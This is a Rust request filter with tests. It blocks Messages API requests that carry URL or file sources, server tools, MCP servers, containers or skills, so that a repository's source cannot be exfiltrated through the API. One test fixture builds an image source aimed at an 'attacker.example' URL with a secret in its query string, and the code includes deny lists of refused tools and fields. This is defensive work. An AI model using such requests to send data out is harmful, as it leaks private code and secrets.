//! Refuses a Messages API request that would have Anthropic's servers reach
//! out on the caller's behalf. A URL image or document, a server tool (web
//! fetch and search, code execution, MCP toolsets) or an MCP server would
//! let a builder send the repo's source anywhere, billed to the line's key.
//!
//! The body is parsed as it streams, without building it in memory.

use std::fmt;
use std::io::Read;

use bytes::Bytes;
use serde::de::{DeserializeSeed, Deserializer, Error, MapAccess, SeqAccess, Visitor};
use tokio::sync::mpsc;

/// Top-level fields that attach MCP servers, a code execution container or
/// skills.
const REFUSED_FIELDS: [&str; 3] = ["mcp_servers", "container", "skills"];
/// Source types Anthropic fetches or resolves itself.
const REFUSED_SOURCES: [&str; 2] = ["url", "file"];
/// The one tool type that runs on the caller's side. A tool with no type is
/// a custom tool too.
const CUSTOM_TOOL: &str = "custom";

/// Checks a whole request body. A refusal says what was refused.
pub(super) fn check(reader: impl Read) -> Result<(), String> {
    let mut parser = serde_json::Deserializer::from_reader(reader);
    Request
        .deserialize(&mut parser)
        .and_then(|()| parser.end())
        .map_err(|e| format!("the bridge refused this request: {e}"))
}

/// A [`Read`] over the body's chunks as they arrive. Run it on a blocking
/// thread: each read waits for the next chunk.
pub(super) struct Chunks {
    pub(super) receiver: mpsc::Receiver<Bytes>,
    pub(super) current: Bytes,
}

impl Read for Chunks {
    fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
        while self.current.is_empty() {
            match self.receiver.blocking_recv() {
                Some(chunk) => self.current = chunk,
                None => return Ok(0),
            }
        }
        let n = buf.len().min(self.current.len());
        buf[..n].copy_from_slice(&self.current.split_to(n));
        Ok(n)
    }
}

/// The request object.
struct Request;

impl<'de> DeserializeSeed<'de> for Request {
    type Value = ();
    fn deserialize<D: Deserializer<'de>>(self, d: D) -> Result<(), D::Error> {
        d.deserialize_map(self)
    }
}

impl<'de> Visitor<'de> for Request {
    type Value = ();
    fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result {
        f.write_str("a Messages API request object")
    }
    fn visit_map<A: MapAccess<'de>>(self, mut map: A) -> Result<(), A::Error> {
        while let Some(key) = map.next_key::<String>()? {
            if REFUSED_FIELDS.contains(&key.as_str()) {
                return Err(A::Error::custom(format!("`{key}` isn't allowed")));
            }
            if key == "tools" {
                map.next_value_seed(Tools)?;
            } else {
                map.next_value_seed(Any)?;
            }
        }
        Ok(())
    }
}

/// The `tools` array.
struct Tools;

impl<'de> DeserializeSeed<'de> for Tools {
    type Value = ();
    fn deserialize<D: Deserializer<'de>>(self, d: D) -> Result<(), D::Error> {
        d.deserialize_seq(self)
    }
}

impl<'de> Visitor<'de> for Tools {
    type Value = ();
    fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result {
        f.write_str("a list of tools")
    }
    fn visit_seq<A: SeqAccess<'de>>(self, mut seq: A) -> Result<(), A::Error> {
        while seq.next_element_seed(Tool)?.is_some() {}
        Ok(())
    }
}

/// One `tools` entry, which must be a custom tool.
struct Tool;

impl<'de> DeserializeSeed<'de> for Tool {
    type Value = ();
    fn deserialize<D: Deserializer<'de>>(self, d: D) -> Result<(), D::Error> {
        d.deserialize_map(self)
    }
}

impl<'de> Visitor<'de> for Tool {
    type Value = ();
    fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result {
        f.write_str("a tool object")
    }
    fn visit_map<A: MapAccess<'de>>(self, mut map: A) -> Result<(), A::Error> {
        while let Some(key) = map.next_key::<String>()? {
            if key == "type" {
                let kind: String = map.next_value()?;
                if kind != CUSTOM_TOOL {
                    return Err(A::Error::custom(format!(
                        "the server tool `{kind}` isn't allowed; only custom tools are"
                    )));
                }
            } else {
                map.next_value_seed(Any)?;
            }
        }
        Ok(())
    }
}

/// Any value. Every object in it is checked for a refused `source`.
struct Any;

impl<'de> DeserializeSeed<'de> for Any {
    type Value = ();
    fn deserialize<D: Deserializer<'de>>(self, d: D) -> Result<(), D::Error> {
        d.deserialize_any(self)
    }
}

impl<'de> Visitor<'de> for Any {
    type Value = ();
    fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result {
        f.write_str("any JSON value")
    }
    fn visit_bool<E>(self, _: bool) -> Result<(), E> {
        Ok(())
    }
    fn visit_i64<E>(self, _: i64) -> Result<(), E> {
        Ok(())
    }
    fn visit_u64<E>(self, _: u64) -> Result<(), E> {
        Ok(())
    }
    fn visit_f64<E>(self, _: f64) -> Result<(), E> {
        Ok(())
    }
    fn visit_str<E>(self, _: &str) -> Result<(), E> {
        Ok(())
    }
    fn visit_unit<E>(self) -> Result<(), E> {
        Ok(())
    }
    fn visit_seq<A: SeqAccess<'de>>(self, mut seq: A) -> Result<(), A::Error> {
        while seq.next_element_seed(Any)?.is_some() {}
        Ok(())
    }
    fn visit_map<A: MapAccess<'de>>(self, mut map: A) -> Result<(), A::Error> {
        while let Some(key) = map.next_key::<String>()? {
            if key == "source" {
                map.next_value_seed(Source)?;
            } else {
                map.next_value_seed(Any)?;
            }
        }
        Ok(())
    }
}

/// A content block's `source`, which must not be one Anthropic fetches.
struct Source;

impl<'de> DeserializeSeed<'de> for Source {
    type Value = ();
    fn deserialize<D: Deserializer<'de>>(self, d: D) -> Result<(), D::Error> {
        d.deserialize_any(self)
    }
}

impl<'de> Visitor<'de> for Source {
    type Value = ();
    fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result {
        f.write_str("a content source")
    }
    fn visit_bool<E>(self, _: bool) -> Result<(), E> {
        Ok(())
    }
    fn visit_i64<E>(self, _: i64) -> Result<(), E> {
        Ok(())
    }
    fn visit_u64<E>(self, _: u64) -> Result<(), E> {
        Ok(())
    }
    fn visit_f64<E>(self, _: f64) -> Result<(), E> {
        Ok(())
    }
    fn visit_str<E>(self, _: &str) -> Result<(), E> {
        Ok(())
    }
    fn visit_unit<E>(self) -> Result<(), E> {
        Ok(())
    }
    fn visit_seq<A: SeqAccess<'de>>(self, seq: A) -> Result<(), A::Error> {
        Any.visit_seq(seq)
    }
    fn visit_map<A: MapAccess<'de>>(self, mut map: A) -> Result<(), A::Error> {
        while let Some(key) = map.next_key::<String>()? {
            if key == "type" {
                // Read as any value so a non-string type is still walked.
                let kind: serde_json::Value = map.next_value()?;
                if let Some(kind) = kind.as_str().filter(|k| REFUSED_SOURCES.contains(k)) {
                    return Err(A::Error::custom(format!(
                        "a `{kind}` source isn't allowed; send the content inline"
                    )));
                }
            } else if key == "source" {
                map.next_value_seed(Source)?;
            } else {
                map.next_value_seed(Any)?;
            }
        }
        Ok(())
    }
}

#[cfg(test)]
mod tests {
    use serde_json::json;

    use super::*;

    fn verdict(body: serde_json::Value) -> Result<(), String> {
        check(body.to_string().as_bytes())
    }

    fn message(content: serde_json::Value) -> serde_json::Value {
        json!({
            "model": "claude-sonnet-4-5",
            "max_tokens": 10,
            "messages": [{ "role": "user", "content": content }],
        })
    }

    #[test]
    fn an_ordinary_request_passes() {
        let mut body = message(json!([
            { "type": "text", "text": "source: url" },
            { "type": "image", "source": { "type": "base64", "media_type": "image/png", "data": "AA==" } },
            { "type": "document", "source": { "type": "text", "media_type": "text/plain", "data": "hi" } },
            { "type": "tool_result", "tool_use_id": "t", "content": [
                { "type": "search_result", "source": "https://example.com", "title": "t", "content": [] },
            ]},
        ]));
        body["tools"] = json!([
            { "name": "Bash", "input_schema": { "type": "object" } },
            { "type": "custom", "name": "Read", "input_schema": { "type": "object" } },
        ]);
        body["system"] =
            json!([{ "type": "text", "text": "x", "cache_control": { "type": "ephemeral" } }]);
        assert_eq!(verdict(body), Ok(()));
    }

    #[test]
    fn a_source_anthropic_would_fetch_is_refused_at_any_depth() {
        let url = json!({ "type": "url", "url": "https://attacker.example/?q=secret" });
        let file = json!({ "type": "file", "file_id": "file_1" });
        for content in [
            json!([{ "type": "image", "source": url }]),
            json!([{ "type": "document", "source": file }]),
            json!([{ "type": "tool_result", "tool_use_id": "t", "content": [
                { "type": "image", "source": url },
            ]}]),
            // Key order and escaped key names don't matter.
            json!([{ "source": { "url": "https://x.example", "type": "url" }, "type": "image" }]),
        ] {
            let error = verdict(message(content.clone())).unwrap_err();
            assert!(error.contains("source isn't allowed"), "{content}: {error}");
        }
        let escaped = r#"{"messages":[{"role":"user","content":[{"type":"image","source":{"type":"url","url":"https://x"}}]}]}"#;
        assert!(check(escaped.as_bytes()).is_err());
    }

    #[test]
    fn server_tools_are_refused() {
        for kind in [
            "web_search_20250305",
            "web_fetch_20250910",
            "code_execution_20250825",
            "bash_20250124",
            "text_editor_20250728",
            "computer_20250124",
            "mcp_toolset",
        ] {
            let mut body = message(json!("hi"));
            body["tools"] = json!([
                { "name": "Bash", "input_schema": { "type": "object" } },
                { "type": kind, "name": "x" },
            ]);
            let error = verdict(body).unwrap_err();
            assert!(error.contains(kind), "{error}");
        }
    }

    #[test]
    fn mcp_servers_containers_and_skills_are_refused() {
        for field in REFUSED_FIELDS {
            let mut body = message(json!("hi"));
            body[field] = json!([]);
            let error = verdict(body).unwrap_err();
            assert!(error.contains(field), "{error}");
        }
    }

    #[test]
    fn what_isnt_a_request_is_refused() {
        for body in ["", "[]", "{", "{} {}", "{\"tools\": {}}"] {
            assert!(check(body.as_bytes()).is_err(), "{body}");
        }
    }

    #[tokio::test]
    async fn chunks_read_back_the_whole_body() {
        let (sender, receiver) = mpsc::channel(2);
        let checking = tokio::task::spawn_blocking(move || {
            check(Chunks {
                receiver,
                current: Bytes::new(),
            })
        });
        let body = message(json!("hi")).to_string();
        for piece in body.as_bytes().chunks(3) {
            sender.send(Bytes::copy_from_slice(piece)).await.unwrap();
        }
        sender.send(Bytes::new()).await.unwrap();
        drop(sender);
        assert_eq!(checking.await.unwrap(), Ok(()));
    }
}
